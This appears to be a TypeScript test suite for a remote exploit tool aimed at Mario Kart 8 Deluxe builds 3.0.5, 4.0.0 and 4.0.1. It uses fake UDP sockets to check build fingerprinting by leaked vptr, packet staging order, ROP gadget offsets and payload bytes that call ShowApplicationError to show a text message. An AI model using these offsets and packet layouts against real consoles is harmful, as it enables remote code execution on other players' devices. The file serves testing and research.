import * as assert from "node:assert/strict";
import { test } from "node:test";
import { parseCliArgs, USAGE, type ResolvedExploitOptions } from "../../src/options.ts";
import { makeTestOptions } from "../helpers/options.ts";
import { buildApplicationErrorArg } from "../../src/core/error_arg.ts";
import type { Logger } from "../../src/core/logger.ts";
import type { ProbeResult } from "../../src/core/probe.ts";
import type { UdpSocket } from "../../src/core/udp.ts";
import type { WValues } from "../../src/core/wire.ts";
import {
  runExploitAuto,
  selectAutoProfileByVptr,
  selectV4ProfileByVptr,
  type AutoDeps
} from "../../src/versions/auto.ts";
import { L3_SEQ } from "../../src/versions/v400/exploit.ts";
import { V400_PROFILE, V401_PROFILE } from "../../src/versions/index.ts";
import { V305_PROFILE } from "../../src/versions/v305/profile.ts";

const MAIN_BASE = 0x8504000n;
const W: WValues = { w20: 0xc0a8016c0000c000n, w28: 0x18083206, w2c: 0x016cc000 };
const LOGGER: Logger = { info: () => {}, debug: () => {} };

function autoOptions(extra: string[] = []): ResolvedExploitOptions {
  return makeTestOptions(extra);
}

class FakeSocket {
  sent: Array<{ data: Buffer; port: number; host: string }> = [];
  closed = false;
  address = "127.0.0.1:45124";

  async send(data: Buffer, port: number, host: string): Promise<number> {
    this.sent.push({ data: Buffer.from(data), port, host });
    return data.length;
  }

  async close(): Promise<void> {
    this.closed = true;
  }

  boundAddress(): string {
    return this.address;
  }
}

function asUdp(socket: FakeSocket): UdpSocket {
  return socket as unknown as UdpSocket;
}

test("selectV4ProfileByVptr selects 4.0.0/4.0.1 by low12 and rejects v3 0x560", () => {
  const sel400 = selectV4ProfileByVptr(MAIN_BASE + 0x12d9580n);
  assert.equal(sel400.profile.id, "4.0.0");
  assert.equal(sel400.profile, V400_PROFILE);
  assert.equal(sel400.mainBase, MAIN_BASE);
  assert.equal(sel400.low12, 0x580);

  const sel401 = selectV4ProfileByVptr(MAIN_BASE + 0x12d8620n);
  assert.equal(sel401.profile.id, "4.0.1");
  assert.equal(sel401.profile, V401_PROFILE);
  assert.equal(sel401.mainBase, MAIN_BASE);
  assert.equal(sel401.low12, 0x620);

  assert.throws(
    () => selectV4ProfileByVptr(MAIN_BASE + 0x12d3560n),
    /unknown MK8DX build.*0x560.*refusing N-1\/K-1\/L-3/i
  );
  assert.throws(
    () => selectV4ProfileByVptr(MAIN_BASE + 0x123n),
    /unknown MK8DX build.*low12 0x123.*refusing N-1\/K-1\/L-3/i
  );
  assert.throws(() => selectV4ProfileByVptr(0x12d9580n), /refusing N-1\/K-1\/L-3/);
  assert.throws(() => selectV4ProfileByVptr(0x12d9580n - 0x1000n), /refusing N-1\/K-1\/L-3/);
  assert.throws(() => selectV4ProfileByVptr(MAIN_BASE + 0x12d9581n), /unknown MK8DX build/);
  assert.throws(() => selectV4ProfileByVptr(0n), /invalid leaked vptr/);
});

test("selectAutoProfileByVptr selects unified v3 on 0x560 and v4 on 0x580/0x620", () => {
  const sel305 = selectAutoProfileByVptr(MAIN_BASE + 0x12d3560n);
  assert.equal(sel305.profile.id, "3.0.5");
  assert.equal(sel305.profile, V305_PROFILE);
  assert.equal(sel305.mainBase, MAIN_BASE);
  assert.equal(sel305.low12, 0x560);
  assert.equal(sel305.profile.chain, "v304-b1-rop");

  const sel400 = selectAutoProfileByVptr(MAIN_BASE + 0x12d9580n);
  assert.equal(sel400.profile.id, "4.0.0");
  assert.equal(sel400.profile, V400_PROFILE);
  assert.equal(sel400.mainBase, MAIN_BASE);
  assert.equal(sel400.low12, 0x580);

  const sel401 = selectAutoProfileByVptr(MAIN_BASE + 0x12d8620n);
  assert.equal(sel401.profile.id, "4.0.1");
  assert.equal(sel401.profile, V401_PROFILE);
  assert.equal(sel401.mainBase, MAIN_BASE);
  assert.equal(sel401.low12, 0x620);

  assert.throws(
    () => selectAutoProfileByVptr(MAIN_BASE + 0x123n),
    /unknown MK8DX build.*low12 0x123.*refusing B-1\/N-1\/K-1\/L-3/i
  );
  assert.throws(() => selectAutoProfileByVptr(MAIN_BASE + 0x12d3561n), /unknown MK8DX build/);
  assert.throws(() => selectAutoProfileByVptr(0x12d3560n), /refusing B-1\/N-1\/K-1\/L-3/);
  assert.throws(() => selectAutoProfileByVptr(0n), /invalid leaked vptr/);
});

test("CLI defaults and minimal option surface", () => {
  const defaults = parseCliArgs([]);
  assert.equal(defaults.version, "auto");
  assert.equal(defaults.targetHost, "127.0.0.1");
  assert.equal(defaults.text, "Mario Kristmas!");
  assert.equal(defaults.verbose, false);

  // Removed payload-mode flags must fail as unknown options.
  for (const args of [
    ["--idle-park"],
    ["--survivable-display"],
    ["--survivable-display=1"],
    ["--survivable-write", "0x1"],
    ["--write-addr", "0x1362f00"]
  ]) {
    assert.throws(() => parseCliArgs(args), /Unknown option/);
  }

  // Removed diagnostic, timing and override flags must fail as unknown options.
  for (const flag of [
    "--victim-lan-ip",
    "--broadcast-ip",
    "--source-ip",
    "--port-a",
    "--port-b",
    "--browse-port",
    "--pia-port",
    "--w20",
    "--w28",
    "--w2c",
    "--timeout-ms",
    "--type3-timeout-ms",
    "--pia-tick-ms",
    "--wait-ms",
    "--scratch",
    "--sdk-delta",
    "--n1-attempts",
    "--browse-attempts",
    "--creations",
    "--creation-gap-ms",
    "--ack-timeout-ms",
    "--fill-retries",
    "--echo-timeout-ms",
    "--echo-attempts",
    "--fill-cycles",
    "--probe-attempts",
    "--probe-timeout-ms"
  ]) {
    assert.throws(() => parseCliArgs([flag, "1"]), /Unknown option/, flag);
  }

  // Default clean-return display allows 36 ASCII bytes for all profiles and auto; 37 is rejected.
  for (const version of ["3.0.4", "3.0.5", "4.0.0", "4.0.1", "v304", "v305", "v400", "v401", "auto"]) {
    assert.doesNotThrow(() => parseCliArgs(["--version", version, "--text", "x".repeat(36)]));
    assert.throws(() => parseCliArgs(["--version", version, "--text", "x".repeat(37)]), /at most 36/);
  }
  const resolved = makeTestOptions(["--text", "x".repeat(36)]);
  assert.equal(resolved.version, "auto");
  assert.equal(resolved.text.length, 36);

  assert.match(USAGE, /--version <id>/);
  assert.match(USAGE, /--target <ipv4>/);
  assert.match(USAGE, /--text <ascii>/);
  assert.match(USAGE, /auto/);
  assert.match(USAGE, /clean-return display/i);
  assert.match(USAGE, /36 ASCII/);
  assert.doesNotMatch(USAGE, /--survivable-display/);
  assert.doesNotMatch(USAGE, /--survivable-write/);
  assert.doesNotMatch(USAGE, /--write-addr/);
  assert.doesNotMatch(USAGE, /--idle-park/);
  assert.doesNotMatch(USAGE, /--probe-attempts/);
  assert.doesNotMatch(USAGE, /--sdk-delta/);
  assert.match(USAGE, /0x560/);
  assert.match(USAGE, /0x580/);
  assert.match(USAGE, /0x620/);
  assert.match(USAGE, /post-K_pia/i);
});

function silentProbe(): ProbeResult {
  return { reply: false, attempts: 2, packetsSent: 8, timeoutMs: 1000 };
}

function replyProbe(): ProbeResult {
  return {
    reply: true,
    type: 2,
    source: "127.0.0.1:49152",
    length: 0x56,
    attempts: 1,
    packetsSent: 4,
    timeoutMs: 1000
  };
}

test("auto ordering: K_pia -> piaTickMs -> probe -> encrypted W -> ChainA -> clean-return display rounds", async () => {
  const events: string[] = [];
  const socketA = new FakeSocket();
  const socketB = new FakeSocket();
  const deps: Partial<AutoDeps> = {
    deriveKPia: (async () => {
      events.push("kpia");
      return { kPia: Buffer.alloc(16), tail: Buffer.alloc(32), replyCount: 1 };
    }) as AutoDeps["deriveKPia"],
    delay: (async (ms) => {
      events.push(`delay:${ms}`);
    }) as AutoDeps["delay"],
    probePlaintextType3: (async () => {
      events.push("probe");
      return silentProbe();
    }) as AutoDeps["probePlaintextType3"],
    leakType3W: (async () => {
      events.push("w");
      return W;
    }) as AutoDeps["leakType3W"],
    runChainALeakRaw: (async () => {
      events.push("leak");
      return { vptr: MAIN_BASE + 0x12d8620n, socketA: asUdp(socketA) };
    }) as AutoDeps["runChainALeakRaw"],
    stageN1Display: (async (_o, _main, _l, _p, round) => {
      events.push(`n1:${round.kind}:${round.version}`);
    }) as AutoDeps["stageN1Display"],
    createUdpSocket: () => asUdp(socketB),
    bindWithContext: (async () => {
      events.push("bindB");
    }) as AutoDeps["bindWithContext"],
    sendK1: (async () => {
      events.push("k1");
      return 0;
    }) as AutoDeps["sendK1"],
    sendL3: (async (_o, _k, rop, _main, _socket, _logger, _p, _stage, _seq, postDelay) => {
      events.push(`l3:${rop.displayRound}:${rop.version}:${postDelay}`);
      return { packetLength: 0x454 };
    }) as AutoDeps["sendL3"]
  };
  const options = autoOptions();
  options.piaTickMs = 123;
  options.waitMs = 7;
  await runExploitAuto(options, LOGGER, deps);
  assert.deepEqual(events, [
    "kpia",
    "delay:123",
    "probe",
    "w",
    "leak",
    "n1:W3:4096",
    "bindB",
    "k1",
    "l3:0:4096:100",
    "n1:F2:4097",
    "l3:1:4097:7"
  ]);
});

test("auto v4 fail-closed: unknown/misaligned vptr aborts before any display round", async () => {
  for (const vptr of [MAIN_BASE + 0x12d1234n, MAIN_BASE + 0x12d3561n]) {
    const order: string[] = [];
    let n1DisplayCalls = 0;
    let k1Called = 0;
    let l3Called = 0;
    let createdB = 0;
    const socketA = new FakeSocket();
    const deps: Partial<AutoDeps> = {
      deriveKPia: (async () => {
        order.push("kpia");
        return { kPia: Buffer.alloc(16), tail: Buffer.alloc(32), replyCount: 1 };
      }) as AutoDeps["deriveKPia"],
      probePlaintextType3: (async () => {
        order.push("probe");
        return silentProbe();
      }) as AutoDeps["probePlaintextType3"],
      leakType3W: (async () => {
        order.push("w");
        return W;
      }) as AutoDeps["leakType3W"],
      runChainALeakRaw: (async () => {
        order.push("leak");
        return { vptr, socketA: asUdp(socketA) };
      }) as AutoDeps["runChainALeakRaw"],
      stageN1Display: (async () => {
        n1DisplayCalls += 1;
      }) as AutoDeps["stageN1Display"],
      createUdpSocket: () => {
        createdB += 1;
        return asUdp(new FakeSocket());
      },
      sendK1: (async () => {
        k1Called += 1;
        return 0;
      }) as AutoDeps["sendK1"],
      sendL3: (async () => {
        l3Called += 1;
        return { packetLength: 0 };
      }) as AutoDeps["sendL3"],
      delay: (async () => {}) as AutoDeps["delay"]
    };
    await assert.rejects(() => runExploitAuto(autoOptions(), LOGGER, deps), /unknown MK8DX build/);
    assert.deepEqual(order, ["kpia", "probe", "w", "leak"]);
    assert.equal(n1DisplayCalls, 0);
    assert.equal(k1Called, 0);
    assert.equal(l3Called, 0);
    assert.equal(createdB, 0);
    assert.equal(socketA.closed, true);
  }
});

test("auto v3 silent fallback: Chain A 0x560 -> default clean-return display stages V3-A packets then V3-B ShowApplicationError (no N-1/K-1/L-3)", async () => {
  const probe = silentProbe();
  const order: string[] = [];
  const delayCalls: number[] = [];
  const socketA = new FakeSocket();
  const socketB = new FakeSocket();
  const bindCalls: Array<{ address: string; port: number; label: string }> = [];
  let k1 = 0;
  let l3 = 0;
  const deps: Partial<AutoDeps> = {
    deriveKPia: (async () => {
      order.push("kpia");
      return { kPia: Buffer.alloc(16, 0x11), tail: Buffer.alloc(32, 0x22), replyCount: 1 };
    }) as AutoDeps["deriveKPia"],
    probePlaintextType3: (async () => {
      order.push("probe");
      return probe;
    }) as AutoDeps["probePlaintextType3"],
    leakType3W: (async () => {
      order.push("w");
      return W;
    }) as AutoDeps["leakType3W"],
    runChainALeakRaw: (async () => {
      order.push("leak");
      return { vptr: MAIN_BASE + 0x12d3560n, socketA: asUdp(socketA) };
    }) as AutoDeps["runChainALeakRaw"],
    createUdpSocket: () => asUdp(socketB),
    bindWithContext: (async (_socket, address, port, label) => {
      bindCalls.push({ address, port, label });
      order.push("bindB");
    }) as AutoDeps["bindWithContext"],
    sendK1: (async () => {
      k1 += 1;
      throw new Error("K-1 must not be sent for v3");
    }) as AutoDeps["sendK1"],
    sendL3: (async () => {
      l3 += 1;
      throw new Error("L-3 must not be sent for v3");
    }) as AutoDeps["sendL3"],
    delay: (async (ms) => {
      delayCalls.push(ms);
    }) as AutoDeps["delay"]
  };

  const result = await runExploitAuto(autoOptions(), LOGGER, deps);
  const expected = buildApplicationErrorArg("Mario Kristmas!").stores;
  assert.equal(expected.length, 8);
  const S = MAIN_BASE + 0x129b000n;

  assert.equal(result.profileId, "3.0.5");
  assert.equal(result.family, "v3");
  assert.equal(result.low12, 0x560);
  assert.equal(result.vptr, MAIN_BASE + 0x12d3560n);
  assert.equal(result.mainBase, MAIN_BASE);
  assert.equal(result.probe.reply, probe.reply);
  assert.match(result.detectionEvidence, /ChainA vptr low12=0x560.*profile 3\.0\.5/);
  assert.equal(Object.hasOwn(result, "mode"), false);
  assert.equal(Object.hasOwn(result, "survivableDisplay"), false);
  assert.equal(result.packetsSent, 9);
  assert.equal(result.stagingPackets, 8);
  assert.equal(result.storeCount, 8);
  assert.equal(result.innerLen, 0x390);
  assert.equal(result.bodyLen, 0x3a8);
  assert.equal(result.payloadLength, 0x390);
  assert.equal(result.packetLength, 0x3e4);
  assert.equal(result.callTarget, MAIN_BASE + 0x1b63770n);
  assert.equal(result.callArg, S);
  assert.equal(result.scratch, S);
  assert.equal(result.showApplicationError, MAIN_BASE + 0x1b63770n);
  assert.equal(result.call3Gadget, MAIN_BASE + 0x1de3068n);
  assert.equal(result.popG2, MAIN_BASE + 0x10ccn);
  assert.equal(result.scratchRelative, 0x129b000n);
  assert.deepEqual(order, ["kpia", "probe", "w", "leak", "bindB"]);
  assert.deepEqual(bindCalls, [{ address: "127.0.0.1", port: 45124, label: "source B" }]);
  assert.equal(k1, 0);
  assert.equal(l3, 0);

  assert.equal(socketB.sent.length, 9);
  for (let i = 0; i < 8; i += 1) {
    const packet = socketB.sent[i].data;
    assert.equal(packet.length, 0x3e4);
    assert.equal(packet[4], 1);
    assert.equal(packet[0x3c], 6);
    const payload = packet.subarray(0x54);
    assert.equal(payload.length, 0x390);
    assert.equal(payload.readBigUInt64LE(0x348), expected[i].value);
    assert.equal(payload.readBigUInt64LE(0x350), S + BigInt(expected[i].offset));
    assert.equal(payload.readBigUInt64LE(0x360), MAIN_BASE + 0x73c40n);
    assert.equal(payload.readBigUInt64LE(0x368 + 0x18), MAIN_BASE + 0x10ccn);
  }
  const lastPacket = socketB.sent[8].data;
  assert.equal(lastPacket.length, 0x3e4);
  const lastPayload = lastPacket.subarray(0x54);
  assert.equal(lastPayload.readBigUInt64LE(0x348), MAIN_BASE + 0x1b63770n);
  assert.equal(lastPayload.readBigUInt64LE(0x350), S);
  assert.equal(lastPayload.readBigUInt64LE(0x360), MAIN_BASE + 0x1de3068n);
  assert.equal(lastPayload.readBigUInt64LE(0x368 + 0x18), MAIN_BASE + 0x10ccn);
  assert.equal(lastPayload.readBigUInt64LE(0x368 + 0x20), 0n);

  // piaTickMs 500 + 6 staging gaps of 100 ms + final waitMs 1000.
  assert.equal(delayCalls.filter((ms) => ms === 100).length, 8);
  assert.ok(delayCalls.includes(500));
  assert.equal(delayCalls[delayCalls.length - 1], 1000);
  assert.equal(socketA.closed, true);
  assert.equal(socketB.closed, true);
});

test("auto v3 probe reply: routes to L-5 leak then V3-A/V3-B display (no Chain A/N-1/K-1/L-3)", async () => {
  const order: string[] = [];
  const delayCalls: number[] = [];
  const socketA = new FakeSocket();
  const socketB = new FakeSocket();
  const bindCalls: Array<{ address: string; port: number; label: string }> = [];
  let chainA = 0;
  let n1 = 0;
  let k1 = 0;
  let l3 = 0;
  const deps: Partial<AutoDeps> = {
    deriveKPia: (async () => {
      order.push("kpia");
      return { kPia: Buffer.alloc(16, 0x11), tail: Buffer.alloc(32, 0x22), replyCount: 1 };
    }) as AutoDeps["deriveKPia"],
    probePlaintextType3: (async () => {
      order.push("probe");
      return replyProbe();
    }) as AutoDeps["probePlaintextType3"],
    leakType3W: (async () => {
      order.push("w");
      return W;
    }) as AutoDeps["leakType3W"],
    leakV304MainBase: (async (_o, kPia, w, _l, profile, keepAlive, reservedEchoSocket, stage) => {
      order.push("l5");
      assert.equal(kPia.length, 16);
      assert.equal(w, W);
      assert.equal(profile, V305_PROFILE);
      assert.deepEqual(keepAlive, []);
      assert.equal(reservedEchoSocket, asUdp(socketA));
      assert.equal(stage, "[4/6]");
      return { vptr: MAIN_BASE + 0x12d3560n, mainBase: MAIN_BASE };
    }) as AutoDeps["leakV304MainBase"],
    runChainALeakRaw: (async () => {
      chainA += 1;
      throw new Error("Chain A must not run on the probe reply v3 branch");
    }) as AutoDeps["runChainALeakRaw"],
    createUdpSocket: (() => {
      let created = 0;
      return () => {
        created += 1;
        return asUdp(created === 1 ? socketA : socketB);
      };
    })(),
    bindWithContext: (async (_socket, address, port, label) => {
      bindCalls.push({ address, port, label });
    }) as AutoDeps["bindWithContext"],
    stageN1Display: (async () => {
      n1 += 1;
      throw new Error("N-1 must not be staged for v3");
    }) as AutoDeps["stageN1Display"],
    sendK1: (async () => {
      k1 += 1;
      throw new Error("K-1 must not be sent for v3");
    }) as AutoDeps["sendK1"],
    sendL3: (async () => {
      l3 += 1;
      throw new Error("L-3 must not be sent for v3");
    }) as AutoDeps["sendL3"],
    delay: (async (ms) => {
      delayCalls.push(ms);
    }) as AutoDeps["delay"]
  };

  const result = await runExploitAuto(autoOptions(), LOGGER, deps);
  const expected = buildApplicationErrorArg("Mario Kristmas!").stores;
  const S = MAIN_BASE + 0x129b000n;

  assert.equal(result.profileId, "3.0.5");
  assert.equal(result.family, "v3");
  assert.equal(result.low12, 0x560);
  assert.equal(result.vptr, MAIN_BASE + 0x12d3560n);
  assert.equal(result.mainBase, MAIN_BASE);
  assert.equal(result.probe.reply, true);
  assert.match(result.detectionEvidence, /L-5 vptr low12=0x560 -> profile 3\.0\.5/);
  assert.equal(result.packetsSent, 9);
  assert.equal(result.stagingPackets, 8);
  assert.equal(result.callTarget, MAIN_BASE + 0x1b63770n);
  assert.equal(result.callArg, S);
  assert.equal(result.scratch, S);

  assert.deepEqual(order, ["kpia", "probe", "w", "l5"]);
  assert.deepEqual(bindCalls, [
    { address: "127.0.0.1", port: 45123, label: "source A" },
    { address: "127.0.0.1", port: 45124, label: "source B" }
  ]);
  assert.equal(chainA, 0);
  assert.equal(n1, 0);
  assert.equal(k1, 0);
  assert.equal(l3, 0);

  // V3-A staging (8 qword writes for "Mario Kristmas!") then V3-B ShowApplicationError from reserved source B.
  assert.equal(socketB.sent.length, 9);
  for (let i = 0; i < 8; i += 1) {
    const packet = socketB.sent[i].data;
    assert.equal(packet.length, 0x3e4);
    const payload = packet.subarray(0x54);
    assert.equal(payload.readBigUInt64LE(0x348), expected[i].value);
    assert.equal(payload.readBigUInt64LE(0x350), S + BigInt(expected[i].offset));
  }
  const lastPayload = socketB.sent[8].data.subarray(0x54);
  assert.equal(lastPayload.readBigUInt64LE(0x348), MAIN_BASE + 0x1b63770n);
  assert.equal(lastPayload.readBigUInt64LE(0x350), S);
  assert.equal(delayCalls.filter((ms) => ms === 100).length, 8);
  assert.ok(delayCalls.includes(500));
  assert.equal(delayCalls[delayCalls.length - 1], 1000);
  assert.equal(socketA.closed, true);
  assert.equal(socketB.closed, true);
});

test("auto v3 silent fail-closed: bad Chain A fingerprint aborts before any display", async () => {
  for (const vptr of [MAIN_BASE + 0x12d1234n, MAIN_BASE + 0x12d3561n]) {
    let createdB = 0;
    let chainA = 0;
    const socketA = new FakeSocket();
    const deps: Partial<AutoDeps> = {
      deriveKPia: (async () => ({
        kPia: Buffer.alloc(16),
        tail: Buffer.alloc(32),
        replyCount: 1
      })) as AutoDeps["deriveKPia"],
      probePlaintextType3: (async () => silentProbe()) as AutoDeps["probePlaintextType3"],
      leakType3W: (async () => W) as AutoDeps["leakType3W"],
      runChainALeakRaw: (async () => {
        chainA += 1;
        return { vptr, socketA: asUdp(socketA) };
      }) as AutoDeps["runChainALeakRaw"],
      createUdpSocket: () => {
        createdB += 1;
        return asUdp(new FakeSocket());
      },
      bindWithContext: (async () => {}) as AutoDeps["bindWithContext"],
      sendK1: (async () => 0) as AutoDeps["sendK1"],
      sendL3: (async () => ({ packetLength: 0 })) as unknown as AutoDeps["sendL3"],
      stageN1Display: (async () => {}) as AutoDeps["stageN1Display"],
      delay: (async () => {}) as AutoDeps["delay"]
    };
    await assert.rejects(() => runExploitAuto(autoOptions(), LOGGER, deps), /unknown MK8DX build/);
    assert.equal(chainA, 1);
    assert.equal(createdB, 0);
    assert.equal(socketA.closed, true);
  }
});

test("auto v3 probe reply fail-closed: bad L-5 fingerprint aborts before V3-A/V3-B display", async () => {
  for (const leak of [
    { vptr: MAIN_BASE + 0x12d1234n, mainBase: MAIN_BASE },
    { vptr: MAIN_BASE + 0x12d3561n, mainBase: MAIN_BASE },
    { vptr: MAIN_BASE + 0x12d3560n, mainBase: 0n },
    { vptr: MAIN_BASE + 0x12d3560n, mainBase: MAIN_BASE + 0x123n }
  ]) {
    const socketA = new FakeSocket();
    const socketB = new FakeSocket();
    let created = 0;
    let chainA = 0;
    let n1 = 0;
    let k1 = 0;
    let l3 = 0;
    const deps: Partial<AutoDeps> = {
      deriveKPia: (async () => ({
        kPia: Buffer.alloc(16),
        tail: Buffer.alloc(32),
        replyCount: 1
      })) as AutoDeps["deriveKPia"],
      probePlaintextType3: (async () => replyProbe()) as AutoDeps["probePlaintextType3"],
      leakType3W: (async () => W) as AutoDeps["leakType3W"],
      leakV304MainBase: (async () => leak) as AutoDeps["leakV304MainBase"],
      runChainALeakRaw: (async () => {
        chainA += 1;
        throw new Error("Chain A must not run on the probe reply v3 branch");
      }) as AutoDeps["runChainALeakRaw"],
      createUdpSocket: () => {
        created += 1;
        return asUdp(created === 1 ? socketA : socketB);
      },
      bindWithContext: (async () => {}) as AutoDeps["bindWithContext"],
      stageN1Display: (async () => {
        n1 += 1;
      }) as AutoDeps["stageN1Display"],
      sendK1: (async () => {
        k1 += 1;
        return 0;
      }) as AutoDeps["sendK1"],
      sendL3: (async () => {
        l3 += 1;
        return { packetLength: 0 };
      }) as unknown as AutoDeps["sendL3"],
      delay: (async () => {}) as AutoDeps["delay"]
    };
    await assert.rejects(() => runExploitAuto(autoOptions(), LOGGER, deps), /L-5 direct-echo fingerprint mismatch/);
    assert.equal(created, 2);
    assert.equal(chainA, 0);
    assert.equal(n1, 0);
    assert.equal(k1, 0);
    assert.equal(l3, 0);
    assert.equal(socketA.sent.length, 0);
    assert.equal(socketB.sent.length, 0);
    assert.equal(socketA.closed, true);
    assert.equal(socketB.closed, true);
  }
});

test("auto v4 default clean-return display sends rounds (N-1+L-3 per round, K-1 once, no pivot/legacy ROP) for 4.0.0/4.0.1", async () => {
  for (const [profile, offset, low12] of [
    [V400_PROFILE, 0x12d9580, 0x580],
    [V401_PROFILE, 0x12d8620, 0x620]
  ] as const) {
    const order: string[] = [];
    const socketA = new FakeSocket();
    const socketB = new FakeSocket();
    const n1Rounds: Array<{ kind: string; version: number; n1: Buffer; l3Result: unknown }> = [];
    const l3Calls: Array<{
      rop: {
        cleanDisplay?: boolean;
        displayRound?: number;
        displayKind?: string;
        version?: number;
        body: Buffer;
      };
      seq: bigint;
      postDelay: number;
      profile: unknown;
    }> = [];
    let k1Calls = 0;

    const deps: Partial<AutoDeps> = {
      deriveKPia: (async () => {
        order.push("kpia");
        return { kPia: Buffer.alloc(16, 0x11), tail: Buffer.alloc(32, 0x22), replyCount: 1 };
      }) as AutoDeps["deriveKPia"],
      probePlaintextType3: (async () => {
        order.push("probe");
        return silentProbe();
      }) as AutoDeps["probePlaintextType3"],
      leakType3W: (async () => {
        order.push("w");
        return W;
      }) as AutoDeps["leakType3W"],
      runChainALeakRaw: (async () => {
        order.push("leak");
        return { vptr: MAIN_BASE + BigInt(offset), socketA: asUdp(socketA) };
      }) as AutoDeps["runChainALeakRaw"],
      stageN1Display: (async (_o, mainBase, _l, p, round) => {
        assert.equal(mainBase, MAIN_BASE);
        assert.equal(p, profile);
        order.push(`n1:${round.kind}:${round.version}`);
        n1Rounds.push({ kind: round.kind, version: round.version, n1: round.n1, l3Result: round.l3Result });
      }) as AutoDeps["stageN1Display"],
      createUdpSocket: () => asUdp(socketB),
      bindWithContext: (async () => {
        order.push("bindB");
      }) as AutoDeps["bindWithContext"],
      sendK1: (async () => {
        k1Calls += 1;
        order.push("k1");
        return 0;
      }) as AutoDeps["sendK1"],
      sendL3: (async (_o, _k, rop, mainBase, _socket, _logger, p, _stage, seq, postDelay) => {
        assert.equal(mainBase, MAIN_BASE);
        order.push(`l3:${rop.displayRound}:${rop.version}:${postDelay}`);
        l3Calls.push({ rop, seq: seq as bigint, postDelay: postDelay as number, profile: p });
        return { packetLength: 0x454 };
      }) as AutoDeps["sendL3"],
      delay: (async () => {}) as AutoDeps["delay"]
    };

    const result = await runExploitAuto(autoOptions(["--text", "Hello World!"]), LOGGER, deps);
    const S = MAIN_BASE + BigInt(profile.offsets.scratch);
    const V = MAIN_BASE + BigInt(profile.offsets.fakeVptrV);
    const BLK32 = MAIN_BASE + BigInt(profile.offsets.blockWrite32!);
    const TRAMP = MAIN_BASE + BigInt(profile.offsets.callTrampoline!);
    const SHOWAPP = MAIN_BASE + BigInt(profile.offsets.showApplicationError);

    assert.equal(result.profileId, profile.id);
    assert.equal(result.family, "v4-candidate");
    assert.equal(result.low12, low12);
    assert.equal(result.mainBase, MAIN_BASE);
    assert.equal(Object.hasOwn(result, "mode"), false);
    assert.equal(Object.hasOwn(result, "survivableDisplay"), false);
    assert.equal(result.displayChunks, 4);
    assert.equal(result.displayCallTarget, SHOWAPP);
    assert.equal(result.displayCallArg, S);
    assert.equal(result.displayTrampoline, TRAMP);
    assert.equal(result.displayBlockWrite, BLK32);
    assert.equal(result.bodyVersion, 0x1001);
    assert.deepEqual(
      result.displayRounds?.map((r) => r.kind),
      ["W3", "F1"]
    );
    assert.deepEqual(
      result.displayRounds?.map((r) => r.version),
      [0x1000, 0x1001]
    );
    assert.deepEqual(
      result.displayRounds?.map((r) => r.seq),
      [L3_SEQ, L3_SEQ + 1n]
    );
    assert.deepEqual(
      result.displayRounds?.map((r) => r.chunks),
      [3, 1]
    );
    assert.deepEqual(
      result.displayRounds?.map((r) => r.n1PacketLength),
      [0x517, 0x517]
    );
    assert.deepEqual(
      result.displayRounds?.map((r) => r.l3PacketLength),
      [0x454, 0x454]
    );
    assert.deepEqual(
      result.displayRounds?.map((r) => r.displayRecord),
      [undefined, 1]
    );
    assert.equal(result.packetLength, 0x454);
    assert.equal(result.bodyLen, 0x3fc);
    assert.equal(result.storeCount, 0);

    assert.deepEqual(order, [
      "kpia",
      "probe",
      "w",
      "leak",
      "n1:W3:4096",
      "bindB",
      "k1",
      "l3:0:4096:100",
      "n1:F1:4097",
      "l3:1:4097:1000"
    ]);
    assert.equal(k1Calls, 1);
    assert.equal(n1Rounds.length, 2);
    assert.equal(l3Calls.length, 2);
    assert.deepEqual(
      l3Calls.map((c) => c.seq),
      [L3_SEQ, L3_SEQ + 1n]
    );
    assert.deepEqual(
      l3Calls.map((c) => c.postDelay),
      [100, 1000]
    );
    assert.equal(l3Calls[0].profile, profile);
    assert.equal(l3Calls[1].profile, profile);

    assert.equal(n1Rounds[0].kind, "W3");
    assert.equal(n1Rounds[0].n1.length, 0x517);
    const n1Body0 = n1Rounds[0].n1.subarray(5);
    assert.equal(n1Body0.readBigUInt64LE(0x5e), V);
    assert.equal(n1Body0.readBigUInt64LE(0x8e), BLK32);
    assert.equal(n1Body0.readBigUInt64LE(0xee), S - 0x30n);
    assert.equal(n1Body0.readBigUInt64LE(0xfe), S - 0x24n);
    assert.equal(n1Body0.readBigUInt64LE(0x15e), S - 0x18n);
    assert.equal(n1Rounds[1].kind, "F1");
    const n1Body1 = n1Rounds[1].n1.subarray(5);
    assert.equal(n1Body1.readBigUInt64LE(0x5e), V);
    assert.equal(n1Body1.readBigUInt64LE(0x8e), BLK32);
    assert.equal(n1Body1.readBigUInt64LE(0x96), 0x20n);
    assert.equal(n1Body1.readBigUInt64LE(0xfe), S + 0x7e4n);
    assert.equal(n1Body1.readBigUInt64LE(0xd6), V);
    assert.equal(n1Body1.readBigUInt64LE(0xe6), SHOWAPP);
    assert.equal(n1Body1.readBigUInt64LE(0xee), S);
    assert.equal(n1Body1.readBigUInt64LE(0x106), TRAMP);

    const rop0 = l3Calls[0].rop;
    const rop1 = l3Calls[1].rop;
    assert.equal(rop0.cleanDisplay, true);
    assert.equal(rop0.body.length, 0x3fc);
    assert.equal(rop0.body[0], 0x20);
    assert.equal(rop0.body[1], 1);
    assert.equal(rop0.body[2], 0);
    assert.equal(rop0.body.readUInt32BE(4), 0x1000);
    assert.equal(rop0.body[8], 2);
    assert.equal(rop0.body[9], 0);
    assert.equal(rop0.body[10], 3);
    assert.equal(rop0.body[11], 249);
    assert.equal(rop0.body[0x52], 0);
    assert.equal(rop0.body[0x9a], 0);
    assert.equal(rop0.body[0xe2], 0);
    assert.equal(rop0.body.readBigUInt64LE(0x24), 0n);
    assert.equal(rop1.cleanDisplay, true);
    assert.equal(rop1.body.readUInt32BE(4), 0x1001);
    assert.equal(rop1.body[10], 2);
    assert.equal(rop1.body[11], 249);
    assert.equal(rop1.body[0x52], 0);
    assert.equal(rop1.body[0x9a], 0);
    assert.equal(rop1.body.readBigUInt64LE(0x24), 0n);

    assert.equal(socketA.closed, true);
    assert.equal(socketB.closed, true);
  }
});
